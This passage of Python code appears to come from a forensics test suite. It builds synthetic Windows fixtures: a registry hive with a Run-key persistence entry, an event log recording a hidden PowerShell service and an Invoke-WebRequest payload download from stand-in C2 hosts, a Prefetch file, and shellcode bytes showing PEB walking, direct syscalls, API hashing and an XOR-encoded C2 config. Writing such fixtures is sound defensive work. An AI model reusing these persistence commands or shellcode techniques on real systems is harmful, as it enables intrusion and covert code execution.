    def _alloc_cell(payload: bytes) -> int:
        nonlocal cursor
        total = ((4 + len(payload) + 7) // 8) * 8
        rel = cursor
        struct.pack_into("<i", hbin, rel, -total)
        hbin[rel + 4 : rel + 4 + len(payload)] = payload
        cursor += total
        return rel

    def _make_vk(name: str, dtype: int, val_bytes: bytes) -> int:
        data_off = _alloc_cell(val_bytes)
        name_b = name.encode("latin-1")
        vk = bytearray(20 + len(name_b))
        vk[0:2] = b"vk"
        struct.pack_into("<HIIIH", vk, 2, len(name_b), len(val_bytes), data_off, dtype, 0x0001)
        vk[20:] = name_b
        return _alloc_cell(bytes(vk))

    def _make_nk(name: str, *, subkeys: list[int] | None = None, values: list[int] | None = None) -> int:
        sub_off = 0xFFFFFFFF
        sub_cnt = len(subkeys or [])
        if subkeys:
            lh = bytearray(4 + len(subkeys) * 8)
            lh[0:2] = b"lh"
            struct.pack_into("<H", lh, 2, len(subkeys))
            for i, sk in enumerate(subkeys):
                struct.pack_into("<II", lh, 4 + i * 8, sk, 0)
            sub_off = _alloc_cell(bytes(lh))
        val_off = 0xFFFFFFFF
        val_cnt = len(values or [])
        if values:
            vl = bytearray()
            for v in values:
                vl.extend(struct.pack("<I", v))
            val_off = _alloc_cell(bytes(vl))
        name_b = name.encode("latin-1")
        nk = bytearray(0x4C + len(name_b))
        nk[0:2] = b"nk"
        struct.pack_into("<HQ", nk, 2, 0x0020, ft_2027)
        struct.pack_into("<I", nk, 0x14, sub_cnt)
        struct.pack_into("<I", nk, 0x1C, sub_off)
        struct.pack_into("<I", nk, 0x24, val_cnt)
        struct.pack_into("<I", nk, 0x28, val_off)
        struct.pack_into("<H", nk, 0x48, len(name_b))
        nk[0x4C:] = name_b
        return _alloc_cell(bytes(nk))

    # Build Run persistence value
    run_cmd = "C:\\ProgramData\\BenchTemp\\stage_loader.exe --sync https://dfir-c2.example.invalid/reg\x00"
    vk_run = _make_vk("BenchUpdater", 1, run_cmd.encode("utf-16-le"))
    nk_run = _make_nk("Run", values=[vk_run])

    # Build UserAssist ROT13 execution artifact (72-byte Win7+ blob: run_count=5 @ +4, last_exec @ +60)
    ua_target = "C:\\ProgramData\\BenchTemp\\stage_loader.exe"
    ua_rot13 = codecs.encode(ua_target, "rot_13")
    ua_blob = bytearray(72)
    struct.pack_into("<I", ua_blob, 4, 5)
    struct.pack_into("<Q", ua_blob, 60, ft_2027)
    vk_ua = _make_vk(ua_rot13, 3, bytes(ua_blob))
    nk_count = _make_nk("Count", values=[vk_ua])
    nk_guid = _make_nk("{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}", subkeys=[nk_count])
    nk_ua = _make_nk("UserAssist", subkeys=[nk_guid])
    nk_expl = _make_nk("Explorer", subkeys=[nk_ua])

    nk_cv = _make_nk("CurrentVersion", subkeys=[nk_run, nk_expl])
    nk_win = _make_nk("Windows", subkeys=[nk_cv])
    nk_ms = _make_nk("Microsoft", subkeys=[nk_win])
    nk_sw = _make_nk("Software", subkeys=[nk_ms])
    root_off = _make_nk("CMI-CreateHive", subkeys=[nk_sw])

    # 4096-byte regf base block
    base = bytearray(0x1000)
    base[0:4] = b"regf"
    struct.pack_into("<IIQII", base, 4, 7, 7, ft_2027, 1, 5)
    struct.pack_into("<II", base, 36, root_off, len(hbin))
    hive_name_u16 = "NTUSER.DAT\x00".encode("utf-16-le")
    base[48 : 48 + len(hive_name_u16)] = hive_name_u16
    return bytes(base + hbin)


def build_win_dfir_evtx_fixture() -> bytes:
    """Build a valid Windows Event Log (`.evtx`) fixture with BinXML EventID 7045 and 4104 records."""
    ft_2027 = 134170000000000000
    chunk = bytearray(65536)
    chunk[0:8] = b"ElfChnk\x00"
    struct.pack_into("<QQQQ", chunk, 8, 1, 2, 1, 2)

    def _binxml_elem(
        base_chunk_off: int,
        tag: str,
        value: str = "",
        *,
        attr_name: str = "",
        attr_val: str = "",
        children: bytes = b"",
    ) -> bytes:
        b = bytearray()
        has_attr = bool(attr_name)
        b.append(0x41 if has_attr else 0x01)
        # dependency_id(2) + data_size(4) + name_off(4)
        name_off = base_chunk_off + len(b) + 10
        b.extend(struct.pack("<HII", 0xFFFF, 0, name_off))
        # Inline BinXMLName: next(4) + hash(2) + char_cnt(2) + utf16le + NUL(2)
        tag_u16 = tag.encode("utf-16-le")
        b.extend(struct.pack("<IHH", 0, 0, len(tag)))
        b.extend(tag_u16 + b"\x00\x00")
        if has_attr:
            attr_buf = bytearray()
            attr_base = base_chunk_off + len(b) + 4
            attr_buf.append(0x06)
            aname_off = attr_base + len(attr_buf) + 4
            attr_buf.extend(struct.pack("<I", aname_off))
            an_u16 = attr_name.encode("utf-16-le")
            attr_buf.extend(struct.pack("<IHH", 0, 0, len(attr_name)))
            attr_buf.extend(an_u16 + b"\x00\x00")
            av_u16 = attr_val.encode("utf-16-le")
            attr_buf.extend(struct.pack("<BBH", 0x05, 0x01, len(attr_val)))
            attr_buf.extend(av_u16)
            b.extend(struct.pack("<I", len(attr_buf)))
            b.extend(attr_buf)
        if not value and not children:
            b.append(0x03)  # CloseEmptyElement
            return bytes(b)
        b.append(0x02)  # CloseStartElement
        if value:
            v_u16 = value.encode("utf-16-le")
            b.extend(struct.pack("<BBH", 0x05, 0x01, len(value)))
            b.extend(v_u16)
        if children:
            b.extend(children)
        b.append(0x04)  # EndElement
        return bytes(b)

    def _write_record(rec_off: int, rec_id: int, event_id: str, provider: str, channel: str, data_pairs: list[tuple[str, str]]) -> int:
        bx_start = rec_off + 24
        bx = bytearray(b"\x0f\x01\x01\x00")  # FragmentHeader

        # Build inner System + EventData sequentially computing exact chunk offsets
        # Event open:
        ev_hdr = bytearray()
        ev_hdr.append(0x01)
        ev_name_off = bx_start + len(bx) + 1 + 10
        ev_hdr.extend(struct.pack("<HII", 0xFFFF, 0, ev_name_off))
        ev_hdr.extend(struct.pack("<IHH", 0, 0, 5) + "Event".encode("utf-16-le") + b"\x00\x00")
        ev_hdr.append(0x02)
        bx.extend(ev_hdr)

        bx.extend(_binxml_elem(bx_start + len(bx), "Provider", attr_name="Name", attr_val=provider))
        bx.extend(_binxml_elem(bx_start + len(bx), "EventID", event_id))
        bx.extend(_binxml_elem(bx_start + len(bx), "Channel", channel))
        bx.extend(_binxml_elem(bx_start + len(bx), "Computer", "BENCH-WIN11"))
        for k, v in data_pairs:
            bx.extend(_binxml_elem(bx_start + len(bx), "Data", v, attr_name="Name", attr_val=k))

        bx.append(0x04)  # </Event>
        bx.append(0x00)  # EOF

        # Pad record size to multiple of 4
        while (24 + len(bx) + 4) % 4 != 0:
            bx.append(0x00)
        rec_size = 24 + len(bx) + 4
        struct.pack_into("<4sIQQ", chunk, rec_off, b"\x2a\x2a\x00\x00", rec_size, rec_id, ft_2027)
        chunk[bx_start : bx_start + len(bx)] = bx
        struct.pack_into("<I", chunk, rec_off + rec_size - 4, rec_size)
        return rec_off + rec_size

    pos = 512
    pos = _write_record(
        pos,
        1,
        "7045",
        "Service Control Manager",
        "System",
        [
            ("ServiceName", "BenchPersistSvc"),
            ("ImagePath", "powershell.exe -NoP -W Hidden -c https://dfir-c2.example.invalid/svc"),
        ],
    )
    pos = _write_record(
        pos,
        2,
        "4104",
        "Microsoft-Windows-PowerShell",
        "Microsoft-Windows-PowerShell/Operational",
        [
            ("ScriptBlockText", "Invoke-WebRequest https://dfir-c2.example.invalid/ps1 -OutFile C:\\ProgramData\\BenchTemp\\stage_loader.exe"),
        ],
    )
    struct.pack_into("<I", chunk, 48, pos)  # free_space_offset

    # 4096-byte ElfFile header
    hdr = bytearray(4096)
    hdr[0:8] = b"ElfFile\x00"
    struct.pack_into("<QQQIH H H H", hdr, 8, 0, 0, 3, 128, 1, 3, 4096, 1)
    return bytes(hdr + chunk)


def build_win_dfir_prefetch_fixture() -> bytes:
    """Build a valid Windows 10/11 `MAM\\x04` XPRESS-Huffman-compressed Prefetch (v30) fixture."""
    ft_2027 = 134170000000000000
    filenames = (
        "\\VOLUME{01d9-bench}\\WINDOWS\\SYSTEM32\\NTDLL.DLL",
        "\\VOLUME{01d9-bench}\\WINDOWS\\SYSTEM32\\KERNEL32.DLL",
        "\\VOLUME{01d9-bench}\\USERS\\PUBLIC\\TEMP\\STAGE_LOADER.EXE",
        "\\VOLUME{01d9-bench}\\PROGRAMDATA\\BENCH\\DROP.DLL",
    )
    fn_blob = ("\x00".join(filenames) + "\x00").encode("utf-16-le")
    fn_off = 0x130
    total_uncomp = fn_off + len(fn_blob)

    scca = bytearray(total_uncomp)
    struct.pack_into("<I4sII", scca, 0, 30, b"SCCA", 0x11, total_uncomp)
    exe_u16 = "STAGE_LOADER.EXE\x00".encode("utf-16-le")
    scca[16 : 16 + len(exe_u16)] = exe_u16
    struct.pack_into("<I", scca, 76, 0x1A2B3C4D)
    struct.pack_into("<I", scca, 0x54, 0x128)  # Win10 1903+ metrics_off => run_count at 0xC8
    struct.pack_into("<III", scca, 0x64, fn_off, len(fn_blob), 1)
    struct.pack_into("<Q", scca, 0x80, ft_2027)
    struct.pack_into("<I", scca, 0xC8, 5)
    scca[fn_off : fn_off + len(fn_blob)] = fn_blob

    compressed = _compress_xpress_huff_portable(bytes(scca))
    return b"MAM\x04" + struct.pack("<I", len(scca)) + compressed


def build_shellcode_pic_fixture() -> bytes:
    """Build a benign synthetic x64 PIC shellcode with PEB walk, GetPC, syscall, ROR13 hashes, stack string & XOR stub."""
    from ..adapters.shellcode import compute_winapi_hash

    buf = bytearray()
    # 1) x64 stack-aligned prologue + PEB walk (`mov rax, gs:[0x60]`)
    buf += b"\x48\x83\xec\x28"  # sub rsp, 0x28
    buf += b"\x65\x48\x8b\x04\x25\x60\x00\x00\x00"  # mov rax, gs:[0x60]
    # 2) GetPC (`call $+5; pop rbp`)
    buf += b"\xe8\x00\x00\x00\x00\x5d"
    # 3) Direct x64 Windows syscall stub (`mov r10, rcx; mov eax, 0x18; syscall`)
    buf += b"\x4c\x8b\xd1\xb8\x18\x00\x00\x00\x0f\x05"
    # 4) Metasploit/Cobalt Strike ROR13 composite API hashes via `mov r10d, imm32` (`41 BA <hash>`)
    for dll, api in (
        ("kernel32.dll", "VirtualAlloc"),
        ("kernel32.dll", "LoadLibraryA"),
        ("winhttp.dll", "WinHttpOpen"),
        ("winhttp.dll", "WinHttpSendRequest"),
    ):
        hval = compute_winapi_hash(api, "ror13_msf", dll=dll)
        buf += b"\x41\xba" + struct.pack("<I", hval) + b"\xff\xd5"  # call rbp
    # 5) x64 stack-constructed string (`mov dword ptr [rbp - 0x40 + i], imm32`)
    stack_str = b"https://sc-stack.example.invalid/ping\x00\x00\x00"
    for idx in range(0, len(stack_str), 4):
        disp = (-0x40 + idx) & 0xFF
        buf += bytes([0xC7, 0x45, disp]) + stack_str[idx : idx + 4]
    # 6) Single-byte XOR (0x5A) decoder stub (`xor byte [rsi], 0x5A; inc rsi; loop -8`) + encoded JSON C2 body
    #    80 36 5A (3B) + 48 FF C6 (3B) + E2 F8 (2B) -> total loop body = 8B, rel8 = -8 = 0xF8
    buf += b"\x80\x36\x5a\x48\xff\xc6\xe2\xf8"
    tail_plain = (
        b'{"c2_url":"https://sc-c2.example.invalid/stage3","mutex":"Global\\\\BenchScMtx","sleep":45}\x00'
    )
    buf += bytes(b ^ 0x5A for b in tail_plain)
    return bytes(buf)


def build_yara_verify_pe_fixture() -> bytes:
    """Build a minimal valid PE32+ binary with real IAT imports and clean IOC strings for YARA self-verification."""
    e_lfanew = 0x80
    text_raw, text_rva, text_sz = 0x200, 0x1000, 0x200
    rdata_raw, rdata_rva, rdata_sz = 0x400, 0x2000, 0x400
    buf = bytearray(rdata_raw + rdata_sz)

    # DOS & PE32+ headers
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, e_lfanew)
    buf[e_lfanew : e_lfanew + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, e_lfanew + 4, 0x8664, 2, 0x67000000, 0, 0, 0xF0, 0x0022)
    opt = e_lfanew + 24
    struct.pack_into("<H", buf, opt, 0x20B)  # PE32+
    struct.pack_into("<I", buf, opt + 16, text_rva)  # AddressOfEntryPoint
    struct.pack_into("<Q", buf, opt + 24, 0x140000000)  # ImageBase
    struct.pack_into("<II", buf, opt + 32, 0x1000, 0x200)  # SectionAlignment, FileAlignment
    struct.pack_into("<II", buf, opt + 56, 0x3000, 0x200)  # SizeOfImage, SizeOfHeaders
    struct.pack_into("<I", buf, opt + 108, 16)  # NumberOfRvaAndSizes
    # DataDirectory[1] Import Table at RVA 0x2000 (size 60 = 2 descriptors + null)
    struct.pack_into("<II", buf, opt + 112 + 8, rdata_rva, 60)

    # Section headers
    sec_off = opt + 0xF0
    struct.pack_into("<8sIIIIIIHHI", buf, sec_off, b".text\x00\x00\x00", text_sz, text_rva, text_sz, text_raw, 0, 0, 0, 0, 0x60000020)
    struct.pack_into("<8sIIIIIIHHI", buf, sec_off + 40, b".rdata\x00\x00", rdata_sz, rdata_rva, rdata_sz, rdata_raw, 0, 0, 0, 0, 0x40000040)

    # .text minimal stub
    buf[text_raw : text_raw + 4] = b"\x48\x31\xc0\xc3"

    # .rdata Import Directory Table (2 DLLs: kernel32.dll!VirtualAlloc, winhttp.dll!WinHttpSendRequest)
    ilt1_rva = rdata_rva + 0x60
    ilt2_rva = rdata_rva + 0x70
    dll1_rva = rdata_rva + 0x80
    dll2_rva = rdata_rva + 0x90
    hn1_rva = rdata_rva + 0xA0
    hn2_rva = rdata_rva + 0xC0

    # Descriptor 0 (kernel32.dll) & Descriptor 1 (winhttp.dll)
    struct.pack_into("<IIIII", buf, rdata_raw, ilt1_rva, 0, 0, dll1_rva, ilt1_rva)
    struct.pack_into("<IIIII", buf, rdata_raw + 20, ilt2_rva, 0, 0, dll2_rva, ilt2_rva)
    # ILT thunks (64-bit)
    struct.pack_into("<QQ", buf, rdata_raw + 0x60, hn1_rva, 0)
    struct.pack_into("<QQ", buf, rdata_raw + 0x70, hn2_rva, 0)
    # DLL names & Hint/Name entries
    buf[rdata_raw + 0x80 : rdata_raw + 0x80 + 13] = b"kernel32.dll\x00"
    buf[rdata_raw + 0x90 : rdata_raw + 0x90 + 12] = b"winhttp.dll\x00"
    buf[rdata_raw + 0xA0 : rdata_raw + 0xA0 + 15] = b"\x00\x00VirtualAlloc\x00"
    buf[rdata_raw + 0xC0 : rdata_raw + 0xC0 + 21] = b"\x00\x00WinHttpSendRequest\x00"

    # High-signal ASCII & UTF-16LE IOC strings in .rdata
    ioc_blob = (
        b"https://yara-verify.example.invalid/beacon\x00"
        b"HKCU\\Software\\BenchVerify\\Agent\x00"
        + "C:\\ProgramData\\BenchVerify\\agent.bin\x00".encode("utf-16le")
    )
    buf[rdata_raw + 0x100 : rdata_raw + 0x100 + len(ioc_blob)] = ioc_blob
    return bytes(buf)




